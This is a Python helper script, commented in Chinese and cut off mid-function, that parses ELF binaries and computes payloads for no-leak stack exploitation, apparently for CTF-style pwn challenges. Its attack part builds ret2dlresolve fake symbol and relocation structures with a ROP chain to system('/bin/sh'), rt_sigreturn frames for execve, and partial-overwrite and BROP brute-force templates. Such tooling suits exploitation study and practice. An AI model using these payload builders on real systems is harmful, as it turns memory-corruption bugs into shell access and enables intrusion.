#!/usr/bin/env python3
"""pwn-srop-dlresolve-advanced 辅助脚本 —— 无 Leak 栈利用的计算器（零第三方依赖）。

子命令：
  elfinfo    解析 ELF 头/节表/程序头/动态段：列出 .dynsym/.dynstr/.rela.plt/.rel.plt/.plt/.got.plt 的
             地址与大小，逐条打印 st_name/st_info/st_value 与 PLT 桩地址，并给出可写候选区（伪造结构落点）。
             无节表（strip -s 到只剩动态段）时退化为纯 DT_* 解析。
  dlresolve  给定目标函数名与 read 写入地址（可写段），求解 ret2dlresolve 的三段伪造布局：
             st_name 相对偏移、Elf64_Sym/Elf64_Rela（i386 为 Elf32_Rel）、reloc_index、r_info，
             并把 p64 拼接顺序与调用链（plt0 → reloc_index → read 占位）整段打印。
  srop       按 --rax/--rdi/--rsi/--rdx/--rip/--rsp 等生成 rt_sigreturn 的 0xF8 字节 frame
             （amd64 全字段；i386 0x50 字节；AArch64 0x258 字节），槽位表 + hex + p64 拼接一次给全。
  partial    部分覆盖计算：原值/目标/覆盖字节数 → 前缀长度、低 N 位一致性校验、爆破空间与 fork 命中率；
             --brop 额外生成"崩溃 vs 不崩溃"探测脚本骨架（只给模板，结果必须实测填入）。
  selftest   纯内存断言：结构体尺寸、索引换算、frame 槽位、部分覆盖掩码、内置合成 ELF 的解析。

示例：
  python3 helper.py elfinfo --elf ./vuln --json
  python3 helper.py dlresolve --elf ./vuln --func system --addr 0x404100 --arch amd64
  python3 helper.py srop --arch amd64 --rax 59 --rdi 0x404028 --rip 0x40115a --rsp 0x404300 --out artifacts/frame.txt
  python3 helper.py partial --orig 0x555555556a20 --target 0x555555556b30 --bytes 2 --brop --out artifacts/brop.py
"""
from __future__ import annotations

import argparse
import json
import struct
import sys

# ------------------------------------------------------------------ ELF 常量

E_TYPE = {0: "NONE", 1: "REL", 2: "EXEC", 3: "DYN", 4: "CORE"}
E_MACHINE = {
    0x03: "i386", 0x08: "MIPS", 0x14: "PowerPC", 0x16: "S390", 0x28: "ARM",
    0x2A: "SuperH", 0x32: "IA-64", 0x3E: "amd64", 0xB7: "aarch64", 0xF3: "riscv",
}
EI_CLASS = {1: 32, 2: 64}
EI_DATA = {1: "little", 2: "big"}

PT_LOAD, PT_DYNAMIC, PT_INTERP = 1, 2, 3
PT_GNU_STACK, PT_GNU_RELRO = 0x6474E551, 0x6474E552
PT_NAMES = {0: "PT_NULL", 1: "PT_LOAD", 2: "PT_DYNAMIC", 3: "PT_INTERP",
            4: "PT_NOTE", 5: "PT_SHLIB", 6: "PT_PHDR", 7: "PT_TLS",
            0x6474E550: "PT_GNU_EH_FRAME", 0x6474E551: "PT_GNU_STACK",
            0x6474E552: "PT_GNU_RELRO", 0x6474E553: "PT_GNU_PROPERTY"}
PF_X, PF_W, PF_R = 0x1, 0x2, 0x4

SHT_NULL, SHT_PROGBITS, SHT_SYMTAB, SHT_STRTAB, SHT_RELA = 0, 1, 2, 3, 4
SHT_HASH, SHT_DYNAMIC, SHT_NOBITS, SHT_REL, SHT_DYNSYM = 5, 6, 8, 9, 11
SHT_GNU_HASH = 0x6FFFFFF6
SHT_NAMES = {0: "NULL", 1: "PROGBITS", 2: "SYMTAB", 3: "STRTAB", 4: "RELA", 5: "HASH",
             6: "DYNAMIC", 7: "NOTE", 8: "NOBITS", 9: "REL", 10: "SHLIB", 11: "DYNSYM",
             14: "INIT_ARRAY", 15: "FINI_ARRAY", 0x6FFFFFF6: "GNU_HASH",
             0x6FFFFFFE: "VERNEED", 0x6FFFFFFF: "VERDEF", 0x6FFFFFF0: "VERSYM"}
SHF_WRITE, SHF_ALLOC, SHF_EXECINSTR = 0x1, 0x2, 0x4

DT_NULL, DT_NEEDED, DT_PLTRELSZ, DT_PLTGOT, DT_HASH, DT_STRTAB = 0, 1, 2, 3, 4, 5
DT_SYMTAB, DT_RELA, DT_RELASZ, DT_STRSZ, DT_SYMENT = 6, 7, 8, 10, 11
DT_REL, DT_RELSZ, DT_PLTREL, DT_JMPREL = 17, 18, 20, 23
DT_BIND_NOW, DT_FLAGS, DT_FLAGS_1, DT_GNU_HASH = 24, 30, 0x6FFFFFFB, 0x6FFFFEF5
DT_NAMES = {2: "PLTRELSZ", 3: "PLTGOT", 5: "STRTAB", 6: "SYMTAB", 10: "STRSZ", 11: "SYMENT",
            7: "RELA", 8: "RELASZ", 4: "HASH", 23: "JMPREL", 20: "PLTREL",
            0x6FFFFEF5: "GNU_HASH", 24: "BIND_NOW", 30: "FLAGS", 0x6FFFFFFB: "FLAGS_1"}

SYM_BIND = {0: "LOCAL", 1: "GLOBAL", 2: "WEAK", 10: "GNU_UNIQUE"}
SYM_TYPE = {0: "NOTYPE", 1: "OBJECT", 2: "FUNC", 3: "SECTION", 4: "FILE",
            5: "COMMON", 6: "TLS", 10: "GNU_IFUNC"}
RELOC_TYPE = {
    0x3E: {1: "R_X86_64_64", 6: "R_X86_64_GLOB_DAT", 7: "R_X86_64_JUMP_SLOT",
           37: "R_X86_64_IRELATIVE", 5: "R_X86_64_COPY"},
    0x03: {1: "R_386_32", 6: "R_386_GLOB_DAT", 7: "R_386_JUMP_SLOT",
           42: "R_386_IRELATIVE", 5: "R_386_COPY"},
    0xB7: {257: "R_AARCH64_ABS64", 1025: "R_AARCH64_GLOB_DAT", 1026: "R_AARCH64_JUMP_SLOT",
           1032: "R_AARCH64_IRELATIVE"},
}

# ret2dlresolve 结构与常量：Elf64 用 Rela（24 字节，r_addend），i386 用 Rel（8 字节，无 addend）
DL_PARAMS = {
    "amd64": {"symsz": 24, "relsz": 24, "rel_type": 7, "use_addend": True,
              "sym_fmt": "<IBBHQQ", "rel_fmt": "<QQq", "shift": 32, "word": 8,
              "kernel": "x86-64", "r_info_fmt": "(sym_index << 32) | 7"},
    "i386": {"symsz": 16, "relsz": 8, "rel_type": 7, "use_addend": False,
             "sym_fmt": "<IIIBBH", "rel_fmt": "<II", "shift": 8, "word": 4,
             "kernel": "i386", "r_info_fmt": "(sym_index << 8) | 7"},
}

# rt_sigreturn frame：槽位来自 pwntools SigreturnFrame 的实测偏移（fill端 0xF8 字节全部有效）
# amd64：0xF8 = 248 字节，cs/gs/fs/ss 打包在 0xB8 一个 qword（cs 最低位，ss 最高位）
SROP_LAYOUT = {
    "amd64": [
        ("uc_flags", 0x00, 8), ("&uc", 0x08, 8), ("uc_stack.ss_sp", 0x10, 8),
        ("uc_stack.ss_flags", 0x18, 8), ("uc_stack.ss_size", 0x20, 8),
        ("r8", 0x28, 8), ("r9", 0x30, 8), ("r10", 0x38, 8), ("r11", 0x40, 8),
        ("r12", 0x48, 8), ("r13", 0x50, 8), ("r14", 0x58, 8), ("r15", 0x60, 8),
        ("rdi", 0x68, 8), ("rsi", 0x70, 8), ("rbp", 0x78, 8), ("rbx", 0x80, 8),
        ("rdx", 0x88, 8), ("rax", 0x90, 8), ("rcx", 0x98, 8),
        ("rsp", 0xA0, 8), ("rip", 0xA8, 8), ("eflags", 0xB0, 8),
        ("csgsfs", 0xB8, 8), ("err", 0xC0, 8), ("trapno", 0xC8, 8),
        ("oldmask", 0xD0, 8), ("cr2", 0xD8, 8), ("&fpstate", 0xE0, 8),
        ("__reserved", 0xE8, 8), ("sigmask", 0xF0, 8),
    ],
    "i386": [
        ("gs", 0x00, 4), ("fs", 0x04, 4), ("es", 0x08, 4), ("ds", 0x0C, 4),
        ("edi", 0x10, 4), ("esi", 0x14, 4), ("ebp", 0x18, 4), ("esp", 0x1C, 4),
        ("ebx", 0x20, 4), ("edx", 0x24, 4), ("ecx", 0x28, 4), ("eax", 0x2C, 4),
        ("trapno", 0x30, 4), ("err", 0x34, 4), ("eip", 0x38, 4), ("cs", 0x3C, 4),
        ("eflags", 0x40, 4), ("esp_at_signal", 0x44, 4), ("ss", 0x48, 4),
        ("fpstate", 0x4C, 4),
    ],
    "aarch64": [
        ("x0", 0x138, 8), ("x1", 0x140, 8), ("x2", 0x148, 8), ("x3", 0x150, 8),
        ("x4", 0x158, 8), ("x5", 0x160, 8), ("x6", 0x168, 8), ("x7", 0x170, 8),
        ("x8", 0x178, 8), ("x9", 0x180, 8), ("x10", 0x188, 8), ("x11", 0x190, 8),
        ("x12", 0x198, 8), ("x13", 0x1A0, 8), ("x14", 0x1A8, 8), ("x15", 0x1B0, 8),
        ("x16", 0x1B8, 8), ("x17", 0x1C0, 8), ("x18", 0x1C8, 8), ("x19", 0x1D0, 8),
        ("x20", 0x1D8, 8), ("x21", 0x1E0, 8), ("x22", 0x1E8, 8), ("x23", 0x1F0, 8),
        ("x24", 0x1F8, 8), ("x25", 0x200, 8), ("x26", 0x208, 8), ("x27", 0x210, 8),
        ("x28", 0x218, 8), ("x29", 0x220, 8), ("x30", 0x228, 8), ("sp", 0x230, 8),
        ("pc", 0x238, 8), ("magic", 0x250, 8),
    ],
}
SROP_SIZE = {"amd64": 0xF8, "i386": 0x50, "aarch64": 0x258}

# 默认值：cs/ss 用 x86-64 用户态段选择子；eflags 0x202 = IF|bit1（缺了会在 iretq 路径被判非法）
SROP_DEFAULT = {
    "amd64": {"eflags": 0x202, "cs": 0x33, "ss": 0x2B, "gs": 0, "fs": 0},
    "i386": {"eflags": 0x202, "cs": 0x23, "ss": 0x2B, "gs": 0, "fs": 0, "es": 0x2B, "ds": 0x2B},
    "aarch64": {"magic": 0x1000000},
}

RT_SIGRETURN_SYSCALL = {"amd64": 15, "i386": 173, "aarch64": 139}


class HelperError(Exception):
    """带中文 message 的失败；CLI 层统一转 rc=2。"""


def load_binary(path: str) -> bytes:
    try:
        with open(path, "rb") as fh:
            data = fh.read()
    except FileNotFoundError:
        raise HelperError("文件不存在: %s" % path)
    except IsADirectoryError:
        raise HelperError("这是目录不是文件: %s" % path)
    except OSError as exc:
        raise HelperError("读取失败 %s: %s" % (path, exc))
    if len(data) < 64 or data[:4] != b"\x7fELF":
        raise HelperError("不是 ELF（魔数不符）: %s" % path)
    return data


def hexs(value) -> str:
    if value is None:
        return "?"
    if isinstance(value, str):
        return value
    return "0x%x" % value


# ------------------------------------------------------------------ ELF 解析

class Elf:
    """只读 ELF 视图：节表/程序头/动态段/符号/重定位/PLT 桩。32/64 位同一套接口。"""

    def __init__(self, data: bytes, path: str = ""):
        self.data = data
        self.path = path
        self.bits = EI_CLASS.get(data[4], 0)
        self.endian = EI_DATA.get(data[5], "little")
        if self.bits not in (32, 64):
            raise HelperError("EI_CLASS 非法: %d" % data[4])
        self.e = "<" if self.endian == "little" else ">"
        self._parse_header()
        self._parse_sections()
        self._parse_phdrs()
        self._parse_dynamic()

    # -- 基础读取
    def u(self, off: int, size: int) -> int:
        if off < 0 or off + size > len(self.data):
            return 0
        return int.from_bytes(self.data[off:off + size], "little" if self.e == "<" else "big")

    def word(self, off: int) -> int:
        return self.u(off, 8 if self.bits == 64 else 4)

    def cstr(self, off: int) -> str:
        if off < 0 or off >= len(self.data):
            return ""
        end = self.data.find(b"\x00", off)
        if end < 0:
            end = min(len(self.data), off + 256)
        return self.data[off:end].decode("utf-8", "replace")

    def _parse_header(self):
        d = self.data
        self.e_type = self.u(16, 2)
        self.e_machine = self.u(18, 2)
        self.e_version = self.u(20, 4)
        if self.bits == 64:
            self.e_entry = self.u(24, 8)
            self.e_phoff = self.u(32, 8)
            self.e_shoff = self.u(40, 8)
            self.e_flags = self.u(48, 4)
            self.e_ehsize = self.u(52, 2)
            self.e_phentsize = self.u(54, 2)
            self.e_phnum = self.u(56, 2)
            self.e_shentsize = self.u(58, 2)
            self.e_shnum = self.u(60, 2)
            self.e_shstrndx = self.u(62, 2)
        else:
            self.e_entry = self.u(24, 4)
            self.e_phoff = self.u(28, 4)
            self.e_shoff = self.u(32, 4)
            self.e_flags = self.u(36, 4)
            self.e_ehsize = self.u(40, 2)
            self.e_phentsize = self.u(42, 2)
            self.e_phnum = self.u(44, 2)
            self.e_shentsize = self.u(46, 2)
            self.e_shnum = self.u(48, 2)
            self.e_shstrndx = self.u(50, 2)
        # 防御：节表偏移越界等于没有节表（strip 过的样本常见）
        if self.e_shoff <= 0 or self.e_shoff >= len(d) or self.e_shentsize < 40:
            self.e_shnum = 0

    def _parse_sections(self):
        self.sections = []
        shstr_off = 0
        if self.e_shnum:
            base = self.e_shoff + self.e_shstrndx * self.e_shentsize
            if base + self.e_shentsize <= len(self.data):
                shstr_off = self.word(base + (24 if self.bits == 64 else 16))
        for i in range(self.e_shnum):
            base = self.e_shoff + i * self.e_shentsize
            if base + self.e_shentsize > len(self.data):
                break
            if self.bits == 64:
                name = self.u(base, 4)
                stype = self.u(base + 4, 4)
                flags = self.u(base + 8, 8)
                addr = self.u(base + 16, 8)
                off = self.u(base + 24, 8)
                size = self.u(base + 32, 8)
                link = self.u(base + 40, 4)
                info = self.u(base + 44, 4)
                align = self.u(base + 48, 8)
                entsize = self.u(base + 56, 8)
            else:
                name = self.u(base, 4)
                stype = self.u(base + 4, 4)
                flags = self.u(base + 8, 4)
                addr = self.u(base + 12, 4)
                off = self.u(base + 16, 4)
                size = self.u(base + 20, 4)
                link = self.u(base + 24, 4)
                info = self.u(base + 28, 4)
                align = self.u(base + 32, 4)
                entsize = self.u(base + 36, 4)
            self.sections.append({
                "index": i, "name": self.cstr(shstr_off + name),
                "type": stype, "flags": flags, "addr": addr, "off": off,
                "size": size, "link": link, "info": info, "align": align,
                "entsize": entsize,
            })

    def _parse_phdrs(self):
        self.phdrs = []
        for i in range(self.e_phnum):
            base = self.e_phoff + i * self.e_phentsize
            if base + self.e_phentsize > len(self.data):
                break
            if self.bits == 64:
                ptype = self.u(base, 4)
                flags = self.u(base + 4, 4)
                off = self.u(base + 8, 8)
                vaddr = self.u(base + 16, 8)
                filesz = self.u(base + 32, 8)
                memsz = self.u(base + 40, 8)
                align = self.u(base + 48, 8)
            else:
                ptype = self.u(base, 4)
                off = self.u(base + 4, 4)
                vaddr = self.u(base + 8, 4)
                filesz = self.u(base + 16, 4)
                memsz = self.u(base + 20, 4)
                flags = self.u(base + 24, 4)
                align = self.u(base + 28, 4)
            self.phdrs.append({"type": ptype, "flags": flags, "off": off, "vaddr": vaddr,
                               "filesz": filesz, "memsz": memsz, "align": align})

    def _parse_dynamic(self):
        self.dynamic = {}
        self.dynamic_list = []
        dyn = self.section(".dynamic")
        if not dyn:
            for ph in self.phdrs:
                if ph["type"] == PT_DYNAMIC:
                    dyn = {"off": ph["off"], "size": ph["filesz"], "addr": ph["vaddr"]}
                    break
        if not dyn:
            return
        step = 16 if self.bits == 64 else 8
        off = dyn["off"]
        limit = min(off + dyn["size"], len(self.data))
        while off + step <= limit:
            tag = self.word(off)
            val = self.word(off + (8 if self.bits == 64 else 4))
            self.dynamic_list.append((tag, val))
            if tag == DT_NULL:
                break
            self.dynamic.setdefault(tag, val)
            off += step

    # -- 常用访问器
    def section(self, name: str):
        for s in self.sections:
            if s["name"] == name:
                return s
        return None

    def dyn_tag(self, tag: int):
        return self.dynamic.get(tag)

    @property
    def symtab_addr(self):
        sec = self.section(".dynsym")
        if sec:
            return sec["addr"]
        return self.dyn_tag(DT_SYMTAB)

    @property
    def strtab_addr(self):
        sec = self.section(".dynstr")
        if sec:
            return sec["addr"]
        return self.dyn_tag(DT_STRTAB)

    @property
    def strsz(self):
        sec = self.section(".dynstr")
        if sec and not self.dyn_tag(DT_STRSZ):
            return sec["size"]
        return self.dyn_tag(DT_STRSZ) or (self.section(".dynstr") or {}).get("size", 0)

    @property
    def syment(self):
        return self.dyn_tag(DT_SYMENT) or (24 if self.bits == 64 else 16)

    @property
    def jmprel(self):
        sec = self.section(".rela.plt") or self.section(".rel.plt")
        if sec:
            return sec["addr"]
        return self.dyn_tag(DT_JMPREL)

    @property
    def pltrelsz(self):
        sec = self.section(".rela.plt") or self.section(".rel.plt")
        if sec and not self.dyn_tag(DT_PLTRELSZ):
            return sec["size"]
        return self.dyn_tag(DT_PLTRELSZ) or (self.section(".rela.plt") or self.section(".rel.plt") or {}).get("size", 0)

    @property
    def pltrel_is_rela(self):
        """DT_PLTREL=7 → RELA；17 → REL。缺动态段时看节名。"""
        v = self.dyn_tag(DT_PLTREL)
        if v in (7, 17):
            return v == 7
        return self.section(".rela.plt") is not None

    @property
    def relsz(self):
        return (24 if self.pltrel_is_rela else 8) if self.bits == 64 else (12 if self.pltrel_is_rela else 8)

    @property
    def plt_base(self):
        sec = self.section(".plt")
        if sec:
            return sec["addr"], sec["size"]
        return None, 0

    @property
    def got_plt(self):
        base = self.dyn_tag(DT_PLTGOT)
        if base:
            return base
        sec = self.section(".got.plt")
        return sec["addr"] if sec else None

    def plt_stride(self) -> int:
        """PLT 桩步长：x86-64/i386/aarch64 都是 0x10；ARM32 0x0c；MIPS 特殊不走这套。"""
        sec = self.section(".plt")
        if sec and sec["entsize"]:
            return sec["entsize"]
        return 0x10

    def dynsyms(self):
        """符号表：优先节表项数，无节表时按 DT_HASH/GNU_HASH 求边界。"""
        addr = self.symtab_addr
        if not addr:
            return []
        count = None
        sec = self.section(".dynsym")
        if sec and sec["entsize"]:
            count = sec["size"] // sec["entsize"]
        if count is None:
            count = self._count_symbols()
        out = []
        base = self.vaddr_to_off(addr)
        if base is None:
            return []
        for i in range(count):
            off = base + i * self.syment
            if off + self.syment > len(self.data):
                break
            if self.bits == 64:
                st_name = self.u(off, 4)
                st_info = self.u(off + 4, 1)
                st_other = self.u(off + 5, 1)
                st_shndx = self.u(off + 6, 2)
                st_value = self.u(off + 8, 8)
                st_size = self.u(off + 16, 8)
            else:
                st_name = self.u(off, 4)
                st_value = self.u(off + 4, 4)
                st_size = self.u(off + 8, 4)
                st_info = self.u(off + 12, 1)
                st_other = self.u(off + 13, 1)
                st_shndx = self.u(off + 14, 2)
            name = self.cstr(self.vaddr_to_off(self.strtab_addr) + st_name) if st_name else ""
            out.append({
                "index": i, "st_name": st_name, "name": name,
                "st_info": st_info, "bind": SYM_BIND.get(st_info >> 4, "?"),
                "type": SYM_TYPE.get(st_info & 0xF, "?"),
                "st_other": st_other, "st_shndx": st_shndx,
                "st_value": st_value, "st_size": st_size,
                "defined": st_shndx != 0,
            })
        return out

    def _count_symbols(self) -> int:
        """无 .dynsym 节时：用 DT_HASH 的 nchain 或 GNU_HASH 的最大桶索引 + 链长。"""
        h = self.dyn_tag(DT_HASH)
        if h:
            off = self.vaddr_to_off(h)
            if off is not None:
                nchain = self.u(off + 4, 4)
                if nchain:
                    return nchain
        gh = self.dyn_tag(DT_GNU_HASH)
        if gh:
            off = self.vaddr_to_off(gh)
            if off is None:
                return 0
            nbuckets = self.u(off, 4)
            symoffset = self.u(off + 4, 4)
            bloom_size = self.u(off + 8, 4)
            b_off = off + 16 + bloom_size * (8 if self.bits == 64 else 4)
            chain_off = b_off + nbuckets * 4
            last = 0
            for i in range(nbuckets):
                b = self.u(b_off + i * 4, 4)
                if b:
                    last = max(last, b)
            if not last:
                return 0
            # 沿链走到末位（hash chain 的最低位 = end of chain 标志）
            idx = last
            while True:
                v = self.u(chain_off + (idx - symoffset) * 4, 4)
                if v & 1:
                    break
                idx += 1
                if idx > 100000:
                    break
            return idx + 1
        return 0

    def vaddr_to_off(self, vaddr: int):
        for ph in self.phdrs:
            if ph["type"] != PT_LOAD:
                continue
            if ph["vaddr"] <= vaddr < ph["vaddr"] + max(ph["filesz"], ph["memsz"]):
                if vaddr - ph["vaddr"] < ph["filesz"]:
                    return ph["off"] + (vaddr - ph["vaddr"])
                return None
        for s in self.sections:
            if s["type"] == SHT_NOBITS:
                continue
            if s["addr"] and s["addr"] <= vaddr < s["addr"] + s["size"]:
                return s["off"] + (vaddr - s["addr"])
        return None

    def plt_relocs(self):
        """.rela.plt/.rel.plt 逐条：r_offset/r_info/sym/type/addend + 对应 PLT 桩地址。"""
        base = self.jmprel
        off = self.vaddr_to_off(base) if base else None
        if off is None:
            return []
        stride = self.plt_stride()
        plt_addr, plt_size = self.plt_base
        out = []
        n = self.pltrelsz // self.relsz if self.relsz else 0
        for i in range(n):
            p = off + i * self.relsz
            if p + self.relsz > len(self.data):
                break
            if self.bits == 64:
                r_offset = self.u(p, 8)
                r_info = self.u(p + 8, 8)
                addend = self.u(p + 16, 8) if self.pltrel_is_rela else 0
                sym_index = r_info >> 32
                r_type = r_info & 0xFFFFFFFF
            else:
                r_offset = self.u(p, 4)
                r_info = self.u(p + 4, 4)
                addend = self.u(p + 8, 4) if self.pltrel_is_rela else 0
                sym_index = r_info >> 8
                r_type = r_info & 0xFF
            stub = None
            if plt_addr and plt_addr + stride * (i + 1) < plt_addr + plt_size:
                stub = plt_addr + stride * (i + 1)
            out.append({
                "index": i, "r_offset": r_offset, "r_info": r_info,
                "sym_index": sym_index, "r_type": r_type,
                "r_type_name": RELOC_TYPE.get(self.e_machine, {}).get(r_type, "type_%d" % r_type),
                "r_addend": addend, "plt_stub": stub,
                "source": "elf.rela.plt" if self.pltrel_is_rela else "elf.rel.plt",
            })
        return out

    def writable_regions(self):
        """可写且不在 GNU_RELRO 内的区间：伪造 sym/str/rela 只能落这里。"""
        relro = [ph for ph in self.phdrs if ph["type"] == PT_GNU_RELRO]
        out = []
        for ph in self.phdrs:
            if ph["type"] != PT_LOAD or not (ph["flags"] & PF_W):
                continue
            start = ph["vaddr"]
            end = ph["vaddr"] + ph["memsz"]
            for r in relro:
                r_start, r_end = r["vaddr"], r["vaddr"] + r["memsz"]
                if r_end <= start or r_start >= end:
                    continue
                if r_start <= start < r_end:
                    start = r_end
                elif start < r_start < end:
                    out.append((start, min(r_start, end)))
                    start = r_end
            if end - start >= 0x20:
                out.append((start, end))
        merged = []
        for lo, hi in sorted(out):
            if merged and lo <= merged[-1][1]:
                merged[-1] = (merged[-1][0], max(merged[-1][1], hi))
            else:
                merged.append((lo, hi))
        named = []
        for lo, hi in merged:
            label = []
            for s in self.sections:
                if s["flags"] & SHF_WRITE and s["addr"] and lo <= s["addr"] < hi:
                    label.append(s["name"])
            named.append({"start": lo, "end": hi, "size": hi - lo, "sections": label,
                          "page_end": (hi + 0xFFF) & ~0xFFF})
        return named

    def got_span(self):
        """GOT 的占用区间：优先按 .got/.got.plt 节算，无节表时退回 DT_PLTGOT+0x100。"""
        spans = []
        for name in (".got", ".got.plt", ".got.sec"):
            sec = self.section(name)
            if sec and sec["size"]:
                spans.append((sec["addr"], sec["addr"] + sec["size"]))
        if spans:
            return min(s[0] for s in spans), max(s[1] for s in spans)
        base = self.got_plt
        return (base, base + 0x100) if base else None

    def as_dict(self) -> dict:
        return {
            "file": self.path, "bits": self.bits, "endian": self.endian,
            "machine": E_MACHINE.get(self.e_machine, "0x%x" % self.e_machine),
            "machine_id": self.e_machine,
            "type": E_TYPE.get(self.e_type, "0x%x" % self.e_type),
            "entry": hexs(self.e_entry),
            "phnum": self.e_phnum, "shnum": self.e_shnum,
            "has_section_table": bool(self.e_shnum),
        }


# ------------------------------------------------------------------ elfinfo

def elf_summary(elf: Elf) -> dict:
    syms = elf.dynsyms()
    relocs = elf.plt_relocs()
    plt_addr, plt_size = elf.plt_base
    stride = elf.plt_stride()
    by_sym = {}
    for r in relocs:
        if r["sym_index"] < len(syms):
            by_sym[r["sym_index"]] = r
    rows = []
    for s in syms:
        r = by_sym.get(s["index"])
        rows.append({
            "index": s["index"], "name": s["name"] or "<index0>",
            "st_name": s["st_name"], "st_value": hexs(s["st_value"]),
            "st_info": hexs(s["st_info"]), "bind": s["bind"], "type": s["type"],
            "defined": s["defined"], "st_size": s["st_size"],
            "plt_stub": hexs(r["plt_stub"]) if r and r["plt_stub"] else None,
            "got_slot": hexs(r["r_offset"]) if r else None,
            "reloc_index": r["index"] if r else None,
            "source": "elf.dynsym",
        })
    dyn = []
    for tag, val in elf.dynamic_list:
        dyn.append({"tag": hexs(tag),
                    "name": DT_NAMES.get(tag, "DT_%d" % tag if tag < 0x10000000 else "DT_OS_0x%x" % tag),
                    "value": hexs(val)})
    sections = []
    for s in elf.sections:
        if not s["name"]:
            continue
        sections.append({"index": s["index"], "name": s["name"],
                         "type": SHT_NAMES.get(s["type"], str(s["type"])),
                         "addr": hexs(s["addr"]), "size": hexs(s["size"]),
                         "off": hexs(s["off"]),
                         "flags": ("W" if s["flags"] & SHF_WRITE else "-") +
                                  ("A" if s["flags"] & SHF_ALLOC else "-") +
                                  ("X" if s["flags"] & SHF_EXECINSTR else "-")})
    return {
        "elf": elf.as_dict(),
        "anchors": {
            "dynsym": hexs(elf.symtab_addr), "dynstr": hexs(elf.strtab_addr),
            "strsz": elf.strsz, "syment": elf.syment,
            "jmprel": hexs(elf.jmprel), "pltrelsz": elf.pltrelsz,
            "pltrel": "RELA" if elf.pltrel_is_rela else "REL",
            "got_plt": hexs(elf.got_plt),
            "plt0": hexs(plt_addr), "plt_size": hexs(plt_size), "plt_stride": hexs(stride),
            "source": "elf.dynamic + 节表交叉核对",
        },
        "sections": sections,
        "dynamic": dyn,
        "symbols": rows,
        "writable": [dict(start=hexs(r["start"]), end=hexs(r["end"]), size=hexs(r["size"]),
                          sections=r["sections"]) for r in elf.writable_regions()],
        "notes": [
            "PLT 桩 = plt0 + stride*(reloc_index+1)；push 的立即数就是 .rela.plt 的下标",
            "ret2dlresolve 的三个伪造结构必须落在 writable 列表内，且别踩 .dynamic/.got.plt 里的 link_map 状态",
        ],
    }


# ------------------------------------------------------------------ ret2dlresolve

def plan_dlresolve(elf: Elf, func: str, addr: int, arch: str) -> dict:
    p = DL_PARAMS[arch]
    symtab = elf.symtab_addr
    strtab = elf.strtab_addr
    jmprel = elf.jmprel
    if not (symtab and strtab and jmprel):
        raise HelperError("缺 DT_SYMTAB/DT_STRTAB/DT_JMPREL，无法 ret2dlresolve（静态链接或非常规样本）")
    plt_addr, plt_size = elf.plt_base
    if not plt_addr:
        raise HelperError("找不到 .plt（plt0 需要 `push link_map; jmp [got+8]` 桩），请用 --plt0 指定")
    name = func if func.endswith("\x00") else func + "\x00"
    name_b = name.encode()

    # 三个锚点各自的对齐要求：
    #   sym  → (sym_addr - symtab) % symsz == 0（sym_index 必须是整数）
    #   rela → (rela_addr - jmprel) % relsz == 0（reloc_index 必须是整数）
    #   str  → st_name = str_addr - strtab 必须 >0 且 <2^31（32 位有符号偏移）
    chosen = None
    for pad1 in range(0, 0x800):
        sym_addr = addr + pad1
        if (sym_addr - symtab) % p["symsz"]:
            continue
        str_addr = sym_addr + p["symsz"]
        if str_addr <= strtab:
            continue
        st_name = str_addr - strtab
        if st_name >= 0x7FFFFFFF:
            continue
        tail = str_addr + len(name_b)
        for pad2 in range(0, p["relsz"]):
            rela_addr = tail + pad2
            if (rela_addr - jmprel) % p["relsz"] == 0:
                chosen = (pad1, pad2, sym_addr, str_addr, rela_addr, st_name)
                break
        if chosen:
            break
    if not chosen:
        raise HelperError("在 0x%x 附近 0x800 字节内找不到满足三段对齐的落点，换 --addr（建议 0x1000 对齐页内）" % addr)

    pad1, pad2, sym_addr, str_addr, rela_addr, st_name = chosen
    sym_index = (sym_addr - symtab) // p["symsz"]
    reloc_index = (rela_addr - jmprel) // p["relsz"]
    blob_end = rela_addr + p["relsz"]

    # 可写区校验：三段都得在可写页里，且别压到 .got/.got.plt（那里是 link_map/reloc 的运行时状态）
    regions = elf.writable_regions()
    inside = [r for r in regions if r["start"] <= sym_addr and blob_end + 8 <= max(r["end"], r["page_end"])]
    warnings = []
    if not inside:
        warnings.append("伪造区 [0x%x,0x%x) 不在可写段内：SIGSEGV 会出现在 `push` 之前或写 r_offset 时" % (sym_addr, blob_end + 8))
    got_span = elf.got_span()
    if got_span and not (blob_end + 8 <= got_span[0] or sym_addr >= got_span[1]):
        warnings.append("伪造区与 GOT [0x%x,0x%x) 重叠：会踩掉 link_map/_dl_runtime_resolve 指针"
                        % (got_span[0], got_span[1]))
    if reloc_index < 0 or reloc_index > 0x7FFFFFFF:
        warnings.append("reloc_index=%d 超出 int32：plt 桩的 `push imm32` 装不下（本方案用 p64 压栈，仍要保证 _dl_fixup 内 int 截断不越界）" % reloc_index)

    sym_bytes = struct.pack(p["sym_fmt"], st_name, (1 << 4) | 2, 0, 0, 0, 0) if arch == "amd64" \
        else struct.pack(p["sym_fmt"], st_name, 0, 0, (1 << 4) | 2, 0, 0)
    r_info = (sym_index << p["shift"]) | p["rel_type"]
    # r_offset 指向"可写且无所谓被覆盖"的地址：_dl_fixup 会把解析结果写进去（放在 blob 之后最省事）
    r_offset = rela_addr + p["relsz"]
    if arch == "amd64":
        rel_bytes = struct.pack(p["rel_fmt"], r_offset, r_info, 0)
    else:
        rel_bytes = struct.pack(p["rel_fmt"], r_offset, r_info)

    blob = bytearray(blob_end - addr)
    blob[pad1:pad1 + p["symsz"]] = sym_bytes
    blob[str_addr - addr:str_addr - addr + len(name_b)] = name_b
    blob[rela_addr - addr:rela_addr - addr + p["relsz"]] = rel_bytes

    # 调用链：amd64 先摆好 rdi 再跳 plt0；i386 参数在返回地址之后
    if arch == "amd64":
        chain = [
            {"slot": "pad", "value": "A" * 8, "comment": "覆盖到 saved rbp/ret 的填充（偏移按 cyclic 实测）"},
            {"slot": "POP_RDI", "value": "0x<gadget>", "comment": "把 system 的参数放进 rdi（题面有 pop rdi; ret）"},
            {"slot": "BINSH", "value": "0x<可写地址>", "comment": "/bin/sh\\0 也写进伪造区"},
            {"slot": "PLT0", "value": hexs(plt_addr), "comment": "push [got+8]; jmp [got+0x10] → _dl_runtime_resolve"},
            {"slot": "reloc_index", "value": hexs(reloc_index), "comment": "p64(reloc_index)，_dl_fixup 用它定位伪造 Elf64_Rela"},
            {"slot": "RET_DUMMY", "value": "0x<ret>", "comment": "system 返回后的落点（一般填一个 ret gadget 收尾）"},
        ]
    else:
        chain = [
            {"slot": "pad", "value": "A" * 4, "comment": "i386 字长 4，偏移按 cyclic 实测"},
